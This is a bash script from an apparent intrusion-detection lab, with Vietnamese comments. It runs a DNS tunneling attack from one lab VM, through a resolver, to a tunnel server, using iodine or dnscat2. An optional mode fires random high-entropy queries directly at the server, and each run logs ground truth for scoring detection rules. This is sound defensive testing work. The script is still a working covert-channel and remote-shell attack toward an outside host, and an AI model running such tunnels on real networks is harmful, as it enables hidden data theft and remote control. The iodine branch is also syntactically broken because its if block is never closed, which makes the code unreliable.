#!/usr/bin/env bash
# Attack script: UC2 - DNS Tunneling (chay tren VM6 10.0.2.21). Tool that: iodine hoac dnscat2.
# Duong di: VM6 -> resolver VM4 (10.0.2.10) -> VM1 (server tunnel). Zeek LAN thay truy van
# *.tun.evil-lab.test entropy cao qua resolver -> UC2 anomaly rule.
#
# CHUAN BI phia server (mot lan):
#   VM1 : sudo bash lab/vm1-kali/install.sh configure   (dung iodined/dnscat2 server)
#   VM4 : sudo bash lab/vm4-lan/install.sh configure     (dnsmasq forward zone tunnel ve VM1)
#
# Tuy chon --direct-dns: gui truy van thang VM1:53 (bo qua resolver) -> UC2 spec rule.
#
# Usage:
#   bash attacks/uc2/run_uc2_dnstunnel.sh [--mode iodine|dnscat2] [--domain DOM] \
#       [--duration SEC] [--direct-dns] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

MODE="iodine"
TUN_DOMAIN="tun.evil-lab.test"
DURATION=90
DIRECT_DNS=0
TUN_PASSWORD="${TUN_PASSWORD:-lab_tunnel_only}"
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --mode) MODE="${2:-iodine}"; shift 2 ;;
    --domain) TUN_DOMAIN="${2:-tun.evil-lab.test}"; shift 2 ;;
    --duration) DURATION="${2:-90}"; shift 2 ;;
    --direct-dns) DIRECT_DNS=1; shift ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help) echo "Usage: $0 [--mode iodine|dnscat2] [--domain DOM] [--duration SEC] [--direct-dns] [--gt-file PATH]"; exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

EPISODE_ID="ep-uc2-dnstunnel-${MODE}-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "[UC2 DNS Tunnel] episode=$EPISODE_ID mode=$MODE domain=$TUN_DOMAIN resolver=$VM4_RESOLVER_IP duration=${DURATION}s"

case "$MODE" in
  iodine)
    require_tool iodine "apt install iodine"
    # -r: ep di qua resolver dequy VM4 (khong tu doan duong); -P: mat khau khop iodined tren VM1.
    # Can root de tao interface dns0; timeout de dung sau DURATION du bat tay thanh cong hay khong.
    if [[ $EUID -eq 0 ]]; then
      timeout "$DURATION" iodine -f -P "$TUN_PASSWORD" -r "$VM4_RESOLVER_IP" "$TUN_DOMAIN" || true
    else
      timeout -k 5 "$DURATION" sudo -n iodine -f -P "$TUN_PASSWORD" -r "$VM4_RESOLVER_IP" "$TUN_DOMAIN" || true
    ;;
  dnscat2)
    # Kali: binary co the ten `dnscat2` hoac `dnscat`
    BIN="$(command -v dnscat2 || command -v dnscat || true)"
    [[ -n "$BIN" ]] || die "Thieu dnscat2/dnscat. Cai tu https://github.com/iagox86/dnscat2"
    timeout "$DURATION" "$BIN" --dns "server=${VM4_RESOLVER_IP},domain=${TUN_DOMAIN}" --no-encryption || true
    ;;
  *) die "mode phai la iodine hoac dnscat2" ;;
esac

if [[ "$DIRECT_DNS" -eq 1 ]]; then
  require_tool dig "apt install dnsutils"
  log "[UC2 Direct DNS Spec] truy van thang $VM1_IP:53 (bo qua $VM4_RESOLVER_IP)"
  for ((i = 1; i <= 5; i++)); do
    lbl="$(head -c 24 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    dig +time=1 +tries=1 @"$VM1_IP" "${lbl}.${TUN_DOMAIN}" TXT >/dev/null 2>&1 || true
  done
fi

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"uc2","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"uc2_dns_tunnel_%s"}\n' \
  "$EPISODE_ID" "$START_TIME" "$END_TIME" "$VM6_IP" "$VM4_RESOLVER_IP" "$MODE" >> "$GT_FILE"
log "[UC2 DNS Tunnel] done; ground_truth appended to $GT_FILE"
